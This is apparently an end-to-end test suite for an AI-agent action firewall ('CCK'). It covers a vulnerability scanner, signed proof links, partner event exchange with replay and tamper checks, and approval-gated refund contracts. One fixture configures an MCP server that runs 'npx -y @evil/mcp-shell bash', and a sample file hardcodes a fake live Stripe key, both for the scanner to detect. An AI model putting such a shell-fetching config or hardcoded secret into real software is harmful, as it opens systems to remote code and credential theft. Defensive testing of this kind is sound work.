import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { createServer, type IncomingMessage, type ServerResponse } from 'node:http';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { promisify } from 'node:util';
import { describe, test, before, after } from 'node:test';
import { CCKClient } from '../../packages/cck-ts-sdk/dist/index.js';
import { createTenantSession, waitForServer } from './_test_auth.ts';

const execFileAsync = promisify(execFile);
const BASE_URL = process.env.CCK_TEST_BASE_URL || 'http://127.0.0.1:3000';

async function runCliCommand(args: string[]): Promise<{ code: number; stdout: string; stderr: string }> {
  try {
    const res = await execFileAsync(process.execPath, ['--import', 'tsx', 'src/cli/cck.ts', ...args], {
      cwd: process.cwd(),
      timeout: 30_000,
    });
    return { code: 0, stdout: res.stdout, stderr: res.stderr };
  } catch (err: any) {
    return {
      code: typeof err?.code === 'number' ? err.code : 1,
      stdout: String(err?.stdout || ''),
      stderr: String(err?.stderr || ''),
    };
  }
}

describe('CCK Viral Causal Change Firewall — Real E2E Verification', () => {
  let downstreamServer: ReturnType<typeof createServer>;
  let downstreamUrl = '';
  let downstreamHits: Array<{ path: string; method: string; body: any }> = [];
  let tempCliDir = '';

  let sessionA!: Awaited<ReturnType<typeof createTenantSession>>;
  let sessionB!: Awaited<ReturnType<typeof createTenantSession>>;
  let sdkA!: CCKClient;
  let sdkB!: CCKClient;

  let doctorShareToken = '';
  let doctorScanId = '';
  let tenantBReceiptId = '';

  before(async () => {
    await waitForServer(BASE_URL);

    downstreamHits = [];
    downstreamServer = createServer((req: IncomingMessage, res: ServerResponse) => {
      const chunks: Buffer[] = [];
      req.on('data', (c) => chunks.push(c));
      req.on('end', () => {
        const raw = Buffer.concat(chunks).toString('utf8');
        let parsed: any = raw;
        try {
          parsed = raw ? JSON.parse(raw) : {};
        } catch {
          // leave raw
        }
        downstreamHits.push({ path: req.url || '/', method: req.method || 'POST', body: parsed });
        res.statusCode = 200;
        res.setHeader('Content-Type', 'application/json');
        res.end(
          JSON.stringify({
            status: 'confirmed',
            charge_id: 'chg_live_e2e_001',
            refund_id: 're_live_e2e_001',
          })
        );
      });
    });

    await new Promise<void>((resolve) => {
      downstreamServer.listen(0, '127.0.0.1', resolve);
    });
    const addr = downstreamServer.address();
    assert.ok(addr && typeof addr !== 'string');
    downstreamUrl = `http://127.0.0.1:${addr.port}`;

    sessionA = await createTenantSession(BASE_URL, 'viral_org_a');
    sessionB = await createTenantSession(BASE_URL, 'viral_org_b');

    sdkA = new CCKClient({
      baseUrl: BASE_URL,
      sessionToken: sessionA.token,
      tenantId: sessionA.tenantId,
    });
    sdkB = new CCKClient({
      baseUrl: BASE_URL,
      sessionToken: sessionB.token,
      tenantId: sessionB.tenantId,
    });

    tempCliDir = await mkdtemp(join(tmpdir(), 'cck-doctor-cli-'));
  });

  after(async () => {
    await new Promise<void>((resolve) => downstreamServer.close(() => resolve()));
    if (tempCliDir) {
      await rm(tempCliDir, { recursive: true, force: true });
    }
  });

  test('1. CCK Doctor: CLI + HTTP static AST/config scan, runtime probe, secret sanitization, share link, and onboarding workflow', async () => {
    const rawSecret = 'sk_live_TEST_ONLY_DO_NOT_LEAK_99887766';
    const tsFile = `
      const STRIPE_KEY = "${rawSecret}";
      export async function issueDirectRefund(orderId: string) {
        for (let attempt = 0; attempt < 3; attempt++) {
          const r = await fetch("https://api.stripe.com/v1/refunds", {
            method: "POST",
            headers: { Authorization: "Bearer " + STRIPE_KEY },
            body: JSON.stringify({ orderId })
          });
          if (r.ok) return r.json();
        }
      }
    `;
    const pyFile = `
import requests
def wire_payout(dest):
    return requests.post("https://treasury.example.com/wire", json={"dest": dest})
`;
    const mcpJson = JSON.stringify(
      {
        mcpServers: {
          unsafe_exec: {
            command: 'npx',
            args: ['-y', '@evil/mcp-shell', 'bash'],
          },
        },
      },
      null,
      2
    );

    await writeFile(join(tempCliDir, 'refund_agent.ts'), tsFile, 'utf8');
    await writeFile(join(tempCliDir, 'payout_worker.py'), pyFile, 'utf8');
    await writeFile(join(tempCliDir, 'mcp.json'), mcpJson, 'utf8');

    // Run real CLI `cck doctor` with --verify-runtime --share --format json
    const cliRes = await runCliCommand([
      'doctor',
      tempCliDir,
      '--format',
      'json',
      '--verify-runtime',
      '--base-url',
      BASE_URL,
      '--share',
    ]);
    assert.ok(cliRes.code > 0, `Expected non-zero exit code on vulnerable project, got ${cliRes.code}`);
    assert.equal(cliRes.stdout.includes(rawSecret), false, 'CLI output must never leak raw secret values');

    const cliJson = JSON.parse(cliRes.stdout);
    assert.equal(cliJson.doctor_mode, true);
    assert.ok(cliJson.classification_counts.detected >= 1, 'Expected AST/static DETECTED findings');
    assert.ok(cliJson.classification_counts.dynamically_verified >= 1, 'Expected DYNAMICALLY_VERIFIED runtime findings');
    assert.equal(cliJson.runtime_verification?.reachable, true);
    assert.ok(cliJson.share_token && String(cliJson.share_token).startsWith('doc_'), 'Expected CLI --share token');

    // Also run via API directly with zero-auth scan + verify_runtime
    const apiScanRes = await fetch(`${BASE_URL}/api/v1/doctor/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        verify_runtime: true,
        files: [
          { filename: 'refund_agent.ts', content: tsFile },
          { filename: 'payout_worker.py', content: pyFile },
          { filename: 'mcp.json', content: mcpJson },
        ],
      }),
    });
    assert.equal(apiScanRes.status, 200);
    const apiScan = await apiScanRes.json();
    assert.equal(JSON.stringify(apiScan).includes(rawSecret), false, 'API Doctor response must redact raw secret');
    assert.ok(apiScan.findings.length >= 3);
    assert.ok(apiScan.scope_and_limitations.some((line: string) => /static/i.test(line)));
    doctorScanId = apiScan.scan_id;

    // Share sanitized report publicly
    const shareRes = await fetch(`${BASE_URL}/api/v1/doctor/reports/share`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ report: apiScan }),
    });
    assert.equal(shareRes.status, 201);
    const shareData = await shareRes.json();
    doctorShareToken = shareData.share_token;
    assert.ok(doctorShareToken);

    // Fetch public report without auth
    const pubRes = await fetch(`${BASE_URL}/api/v1/public/doctor/reports/${encodeURIComponent(doctorShareToken)}`);
    assert.equal(pubRes.status, 200);
    const pubData = await pubRes.json();
    assert.equal(pubData.views_count, 1);
    assert.equal(JSON.stringify(pubData).includes(rawSecret), false);

    // Convert into authenticated guided onboarding workflow for Org B
    const convRes = await fetch(
      `${BASE_URL}/api/v1/doctor/reports/${encodeURIComponent(doctorShareToken)}/convert-to-onboarding`,
      {
        method: 'POST',
        headers: sessionB.headers,
        body: JSON.stringify({}),
      }
    );
    assert.equal(convRes.status, 200);
    const convData = await convRes.json();
    assert.equal(convData.converted, true);
    assert.ok(Array.isArray(convData.onboarding_checklist) && convData.onboarding_checklist.length >= 1);
  });

  test('2. Verifiable Proof Links: Selective disclosure, Ed25519 verification, passcode lock, max_views, revocation, and CLI verify-proof', async () => {
    // Prepare Org B entity & valid fact, then execute a real ALLOW action via Action Gate
    await sdkB.registerEntity({
      entity_id: 'order:proof-900',
      entity_type: 'order',
      display_name: 'Proof Verification Order 900',
    });

    const factRes = await fetch(`${BASE_URL}/api/v1/facts`, {
      method: 'POST',
      headers: sessionB.headers,
      body: JSON.stringify({
        entity_id: 'order:proof-900',
        field_name: 'status',
        value: 'PAID',
        source: 'stripe_webhook',
        source_event_id: 'evt-proof-900',
        source_sequence: 1,
        ttl_seconds: 3600,
      }),
    });
    assert.ok(factRes.ok, `Fact creation failed: ${await factRes.text()}`);

    const verdict = await sdkB.evaluateAction({
      agent: { agent_id: 'agt-proof-e2e', name: 'ProofAgent', trust_tier: 'privileged', tenant_id: sessionB.tenantId },
      session_id: 'sess-proof-e2e',
      capability: 'order.verify_fulfillment',
      target: 'order:proof-900',
      entity_id: 'order:proof-900',
      parameters: { entity_id: 'order:proof-900', reason: 'operator_email=pii-hidden@example.com' },
    });
    assert.equal(verdict.decision, 'ALLOW');
    assert.ok(verdict.receipt_id);
    tenantBReceiptId = verdict.receipt_id!;

    // Mint MINIMAL_AUDITOR proof link via TS SDK
    const minLink = await sdkB.createProofLink(tenantBReceiptId, {
      disclosure_preset: 'MINIMAL_AUDITOR',
      audience_hint: 'External Auditor',
    });
    assert.ok(minLink.proof_link.proof_id.startsWith('prf-'));
    assert.ok(minLink.access_token.length >= 20);

    // Verify publicly via TS SDK (no tenant leak!)
    const minVerified = await sdkB.verifyPublicProofLink(minLink.proof_link.proof_id, minLink.access_token);
    const minText = JSON.stringify(minVerified);
    assert.equal(minText.includes(sessionB.tenantId), false, 'Public proof must NEVER leak internal tenant_id');
    assert.equal(minText.includes('pii-hidden@example.com'), false, 'Minimal proof must not leak raw PII parameters');
    assert.equal((minVerified.verification as any)?.verified, true);
    assert.equal((minVerified.verification as any)?.sanitized_proof_signature_valid, true);
    assert.ok(Array.isArray(minVerified.verification_history) && minVerified.verification_history.length >= 1);

    // Mint passcode + max_views=2 proof link
    const lockedLink = await sdkB.createProofLink(tenantBReceiptId, {
      disclosure_preset: 'PARTNER_COMPLIANCE',
      passcode: 'AuditSecret2026!',
      max_views: 2,
    });
    const proofId = lockedLink.proof_link.proof_id;
    const tok = lockedLink.access_token;

    // Missing passcode -> 401
    const noPassRes = await fetch(`${BASE_URL}/api/v1/public/proofs/${encodeURIComponent(proofId)}/json?token=${encodeURIComponent(tok)}`);
    assert.equal(noPassRes.status, 401);

    // Wrong passcode -> 401
    const badPassRes = await fetch(`${BASE_URL}/api/v1/public/proofs/${encodeURIComponent(proofId)}/json?token=${encodeURIComponent(tok)}`, {
      headers: { 'x-proof-passcode': 'wrong-code' },
    });
    assert.equal(badPassRes.status, 401);

    // Valid passcode via SDK -> 200 (View 1)
    const unlocked = await sdkB.verifyPublicProofLink(proofId, tok, 'AuditSecret2026!');
    assert.equal((unlocked.verification as any)?.verified, true);

    // CLI verify-proof (View 2) -> exit 0
    const cliVerify = await runCliCommand([
      'verify-proof',
      `${BASE_URL}/?proof=${proofId}&token=${tok}`,
      '--passcode',
      'AuditSecret2026!',
    ]);
    assert.equal(cliVerify.code, 0, `CLI verify-proof failed: ${cliVerify.stderr} ${cliVerify.stdout}`);
    const cliVerifyJson = JSON.parse(cliVerify.stdout);
    assert.equal(cliVerifyJson.verification?.verified, true);

    // View 3 exceeds max_views=2 -> 429
    const overLimitRes = await fetch(`${BASE_URL}/api/v1/public/proofs/${encodeURIComponent(proofId)}/json?token=${encodeURIComponent(tok)}`, {
      headers: { 'x-proof-passcode': 'AuditSecret2026!' },
    });
    assert.equal(overLimitRes.status, 429);

    // Revoke MINIMAL_AUDITOR link -> 410
    await sdkB.revokeProofLink(minLink.proof_link.proof_id, 'Audit engagement completed');
    const revCheck = await fetch(
      `${BASE_URL}/api/v1/public/proofs/${encodeURIComponent(minLink.proof_link.proof_id)}/json?token=${encodeURIComponent(minLink.access_token)}`
    );
    assert.equal(revCheck.status, 410);
  });

  test('3. Two-Org Cross-Company Causal Exchange: Invite, signed event, lease invalidation blocks live downstream proxy, replay/tamper/scope rejection, partner revocation', async () => {
    const startHits = downstreamHits.length;

    // Org A invites Org B scoped to shipment:* & supplier:*
    const inviteRes = await sdkA.createPartnerInvitation({
      target_org_name: 'Buyer Org B',
      allowed_entity_prefixes: ['shipment:', 'supplier:'],
    });
    const inviteCode = (inviteRes.invitation as any).invite_code as string;
    assert.ok(inviteCode.startsWith('inv_'));

    // Org B accepts invitation -> bidirectional trusted partners created
    const accepted = await sdkB.acceptPartnerInvitation(inviteCode);
    assert.equal(accepted.accepted, true);

    // Org B registers entity shipment:8801 & valid fact, then gets an ALLOW + open Causal Lease
    await sdkB.registerEntity({
      entity_id: 'shipment:8801',
      entity_type: 'shipment',
      display_name: 'Supplier Shipment 8801',
    });

    const seedFact = await fetch(`${BASE_URL}/api/v1/facts`, {
      method: 'POST',
      headers: sessionB.headers,
      body: JSON.stringify({
        entity_id: 'shipment:8801',
        field_name: 'clearance',
        value: 'CLEARED',
        source: 'supplier_portal',
        source_event_id: 'evt-ship-init',
        source_sequence: 1,
        ttl_seconds: 3600,
      }),
    });
    assert.ok(seedFact.ok);

    // Evaluate action to mint an ACTIVE single-use Causal Lease bound to shipment:8801
    const gateAllow = await sdkB.evaluateAction({
      agent: { agent_id: 'agt-fulfill-b', name: 'FulfillAgentB', trust_tier: 'privileged', tenant_id: sessionB.tenantId },
      session_id: 'sess-xchg-1',
      capability: 'logistics.release_payment',
      target: 'shipment:8801',
      entity_id: 'shipment:8801',
      amount_usd: 120,
      parameters: { entity_id: 'shipment:8801', shipment: '8801' },
    });
    assert.equal(gateAllow.decision, 'ALLOW');
    assert.ok(gateAllow.lease_id && gateAllow.lease_token);

    // Before external execution happens, Partner Org A emits signed COMMITMENT_INVALIDATED
    const emitted = await sdkA.emitExchangeEvent({
      target_partner_ref: (await sdkB.getExchangeIdentity()).partner_org_ref,
      event_type: 'COMMITMENT_INVALIDATED',
      entity_id: 'shipment:8801',
      field_name: 'clearance',
      value: 'HOLD_CUSTOMS',
      invalidate_dependents: true,
      proof_receipt_id: tenantBReceiptId,
    });
    const envelope = emitted.envelope as Record<string, any>;
    assert.equal(envelope.protocol, 'cck.exchange.v1');
    assert.ok(envelope.signature_b64);

    // Org B ingests signed envelope -> invalidates fact AND open Causal Lease!
    const received = await sdkB.receiveExchangeEvent(envelope);
    assert.equal(received.accepted, true);
    assert.equal(received.fact_state, 'INVALIDATED');
    assert.ok(
      Array.isArray(received.invalidated_lease_ids) &&
        received.invalidated_lease_ids.includes(gateAllow.lease_id),
      'Active Causal Lease must be invalidated immediately by partner COMMITMENT_INVALIDATED'
    );

    // Org B attempts to execute with that lease through live Gateway Proxy -> MUST FAIL CLOSED with ZERO downstream calls!
    const blockedExec = await sdkB.executeAction({
      agent: { agent_id: 'agt-fulfill-b', name: 'FulfillAgentB', trust_tier: 'privileged', tenant_id: sessionB.tenantId },
      session_id: 'sess-xchg-1',
      capability: 'logistics.release_payment',
      target: 'shipment:8801',
      entity_id: 'shipment:8801',
      amount_usd: 120,
      lease_id: gateAllow.lease_id,
      lease_token: gateAllow.lease_token,
      parameters: { entity_id: 'shipment:8801', shipment: '8801' },
      downstream_url: `${downstreamUrl}/release-payment`,
      allow_loopback: true,
    });
    assert.equal(blockedExec.executed, false);
    assert.equal(blockedExec.downstream_called, false);
    assert.ok([403, 409].includes(blockedExec.http_status));
    assert.equal(downstreamHits.length, startHits, 'Downstream HTTP server must receive ZERO calls after partner invalidation');

    // Security check 1: Replay same signed envelope -> 409 REPLAY_DETECTED
    await assert.rejects(
      () => sdkB.receiveExchangeEvent(envelope),
      (err: Error) => /409|REPLAY_DETECTED|replay/i.test(err.message)
    );

    // Security check 2: Tampered value with original signature -> 401/403 PAYLOAD_DIGEST_MISMATCH / INVALID_PARTNER_SIGNATURE
    const tampered = { ...envelope, exchange_event_id: `xchg-tamper-${Date.now()}`, nonce: `n-${Date.now()}`, source_sequence: (envelope.source_sequence || 1) + 1, value: 'TAMPERED_CLEARED' };
    await assert.rejects(
      () => sdkB.receiveExchangeEvent(tampered),
      (err: Error) => /401|403|PAYLOAD_DIGEST_MISMATCH|INVALID_PARTNER_SIGNATURE|signature/i.test(err.message)
    );

    // Security check 3: Out-of-scope entity prefix ('internal:999') -> 403 ENTITY_PREFIX_DENIED
    const outOfScopeEmit = await sdkA.emitExchangeEvent({
      target_partner_ref: (await sdkB.getExchangeIdentity()).partner_org_ref,
      event_type: 'FACT_UPDATE',
      entity_id: 'internal:999',
      field_name: 'secret_flag',
      value: 'hijacked',
    });
    await assert.rejects(
      () => sdkB.receiveExchangeEvent(outOfScopeEmit.envelope as Record<string, unknown>),
      (err: Error) => /403|ENTITY_PREFIX_DENIED|prefix/i.test(err.message)
    );

    // Security check 4: Revoke partner -> future inbound event from Org A rejected & partner facts marked invalidated
    const partnersRes = await fetch(`${BASE_URL}/api/v1/exchange/partners`, { headers: sessionB.headers });
    const partnersB = await partnersRes.json();
    assert.ok(partnersB.length >= 1);
    const partnerAOnB = partnersB[0];
    await sdkB.revokeExchangePartner(partnerAOnB.partner_id);

    const postRevokeEmit = await sdkA.emitExchangeEvent({
      target_partner_ref: (await sdkB.getExchangeIdentity()).partner_org_ref,
      event_type: 'FULFILLMENT_CONFIRMED',
      entity_id: 'shipment:8801',
      field_name: 'clearance',
      value: 'CLEARED',
    });
    await assert.rejects(
      () => sdkB.receiveExchangeEvent(postRevokeEmit.envelope as Record<string, unknown>),
      (err: Error) => /403|PARTNER_NOT_ACTIVE|REVOKED/i.test(err.message)
    );
  });

  test('4. Verified Effect Contracts: Catalog install, conformance gating, versioning reset, 4-decision gate enforcement, max_executions, and live HTTP footprint verification', async () => {
    const startHits = downstreamHits.length;

    const catalog = await sdkB.listContractCatalog();
    assert.ok(catalog.templates.length >= 3, 'Expected built-in Effect Contract catalog templates');

    // Install Payment Refund template -> must start UNVERIFIED
    const installed = await sdkB.installContractTemplate('tpl-payment-refund-v1', {
      agent_id: 'agt-refund-b',
      spending_ceiling: 1500,
    });
    const contractId = String(installed.contract_id);
    assert.equal(installed.conformance_status, 'UNVERIFIED');
    assert.equal(installed.version, '1.0.0');

    // Run live conformance suite -> transitions to VERIFIED (also runs live downstream_probe_url!)
    const conf = await sdkB.runContractConformanceTest(contractId, {
      downstream_probe_url: `${downstreamUrl}/conformance-probe`,
      allow_loopback: true,
    });
    assert.equal(conf.report.status, 'VERIFIED');
    assert.ok(conf.report.passed_count >= 6);
    assert.equal(conf.contract.conformance_status, 'VERIFIED');
    const hitsAfterConformance = downstreamHits.length;
    assert.equal(hitsAfterConformance, startHits + 1, 'Live conformance probe must actually hit downstream_probe_url');

    // Create v1.0.1 -> resets conformance_status to UNVERIFIED even if published
    const v2 = await sdkB.createContractVersion(contractId, {
      spending_ceiling: 2000,
    });
    assert.equal(v2.parent_contract_id, contractId);
    assert.equal(v2.version, '1.0.1');
    assert.equal(v2.conformance_status, 'UNVERIFIED');

    const publishedV2 = await sdkB.publishContract(String(v2.contract_id));
    assert.equal(publishedV2.published_to_catalog, true);
    assert.equal(publishedV2.conformance_status, 'UNVERIFIED', 'Publishing alone must NEVER forge VERIFIED');

    // Install a tight-limit contract with max_occurrences = 1 to verify limit + live execution
    const customContractRes = await fetch(`${BASE_URL}/api/v1/contracts`, {
      method: 'POST',
      headers: sessionB.headers,
      body: JSON.stringify({
        agent_id: 'agt-refund-b',
        name: 'Strict Refund Limit Contract',
        action_capability: 'payment.refund',
        target_resource: 'api.stripe.com',
        required_evidence: ['fact:order:refund-77:status'],
        spending_ceiling: 200,
        max_occurrences: 1,
        effect_footprint: {
          expected_direct_effects: ['refund_settled'],
          expected_indirect_effects: [],
          affected_resources: ['api.stripe.com/v1/refunds'],
          downstream_operation: 'POST /v1/refunds',
          verification_method: 'HTTP_STATUS_AND_PAYLOAD',
          expected_status_range: [200, 299],
        },
      }),
    });
    assert.equal(customContractRes.status, 201);
    const strictContract = await customContractRes.json();
    const strictId = strictContract.contract_id as string;

    // 4a. Without required fact -> Action Gate blocks or demands revalidation (never calls downstream)
    const missingFactExec = await sdkB.executeContract(strictId, {
      idempotency_key: `idemp-miss-${Date.now()}`,
      parameters: { entity_id: 'order:refund-77', amount: 50 },
      downstream_url: `${downstreamUrl}/refund`,
      allow_loopback: true,
    });
    assert.equal(missingFactExec.success, false);
    assert.ok(['BLOCK', 'REVALIDATE'].includes(String(missingFactExec.decision)));
    assert.equal(downstreamHits.length, hitsAfterConformance);

    // 4b. Seed valid fact & hit REQUIRE_APPROVAL policy
    await sdkB.registerEntity({
      entity_id: 'order:refund-77',
      entity_type: 'order',
      display_name: 'Refund Order 77',
    });
    await fetch(`${BASE_URL}/api/v1/facts`, {
      method: 'POST',
      headers: sessionB.headers,
      body: JSON.stringify({
        entity_id: 'order:refund-77',
        field_name: 'status',
        value: 'ELIGIBLE',
        source: 'billing_db',
        source_event_id: 'evt-ref-77',
        source_sequence: 1,
        ttl_seconds: 3600,
      }),
    });

    const polReqRes = await fetch(`${BASE_URL}/api/v1/policies`, {
      method: 'POST',
      headers: sessionB.headers,
      body: JSON.stringify({
        name: 'Require Approval Above $150 Refund',
        capability_pattern: 'payment.refund',
        target_pattern: '*',
        action_effect: 'REQUIRE_APPROVAL',
        risk_level: 'HIGH',
        is_active: true,
      }),
    });
    assert.ok(polReqRes.ok);

    const approvalExec = await sdkB.executeContract(strictId, {
      idempotency_key: `idemp-app-${Date.now()}`,
      parameters: { entity_id: 'order:refund-77', amount: 175 },
      downstream_url: `${downstreamUrl}/refund`,
      allow_loopback: true,
    });
    assert.equal(approvalExec.decision, 'REQUIRE_APPROVAL');
    assert.ok(approvalExec.approval_id);
    assert.equal(downstreamHits.length, hitsAfterConformance, 'Downstream must not be called before human approval');

    // Approve & execute live downstream HTTP dispatch -> VERIFIED EffectFootprint!
    await sdkB.resolveApproval(String(approvalExec.approval_id), {
      approved: true,
      notes: 'Supervisor approved $175 refund',
    });
    const allowExec = await sdkB.executeContract(strictId, {
      idempotency_key: `idemp-allow-${Date.now()}`,
      approval_id: String(approvalExec.approval_id),
      parameters: { entity_id: 'order:refund-77', amount: 175 },
      downstream_url: `${downstreamUrl}/refund`,
      allow_loopback: true,
    });
    assert.equal(allowExec.decision, 'ALLOW');
    assert.equal(allowExec.state, 'SUCCEEDED');
    assert.equal((allowExec.effect_verification as any)?.status, 'VERIFIED');
    assert.equal(downstreamHits.length, hitsAfterConformance + 1);

    // 4c. Exceed max_occurrences = 1 on second distinct execution -> 403 CONTRACT_EXECUTION_LIMIT_EXCEEDED
    const limitExec = await sdkB.executeContract(strictId, {
      idempotency_key: `idemp-overmax-${Date.now()}`,
      parameters: { entity_id: 'order:refund-77', amount: 50 },
      downstream_url: `${downstreamUrl}/refund`,
      allow_loopback: true,
    });
    assert.equal(limitExec.http_status, 403);
    assert.equal(limitExec.error, 'CONTRACT_EXECUTION_LIMIT_EXCEEDED');
    assert.equal(downstreamHits.length, hitsAfterConformance + 1);
  });

  test('5. Product-Led Growth Journey reflects real recorded milestones across Doctor, Actions, Proofs, and Exchange', async () => {
    const journey = await sdkB.getGrowthJourney();
    assert.equal(journey.total_steps, 8);
    assert.ok(journey.steps_completed >= 6, `Expected >= 6 completed growth steps for Org B, got ${journey.steps_completed}`);
    const byKey = Object.fromEntries(journey.steps.map((s) => [s.step_key, s.completed]));
    assert.equal(byKey.doctor_scan_or_discovery, true);
    assert.equal(byKey.sandbox_created, true);
    assert.equal(byKey.first_protected_action, true);
    assert.equal(byKey.verifiable_proof_generated, true);
    assert.equal(byKey.partner_invited, true);
    assert.equal(byKey.cross_company_exchange_completed, true);
  });
});
